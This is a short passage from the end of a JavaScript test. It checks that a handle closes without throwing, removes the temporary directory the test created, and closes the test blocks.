      assert.doesNotThrow(() => dk.close());
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });
});
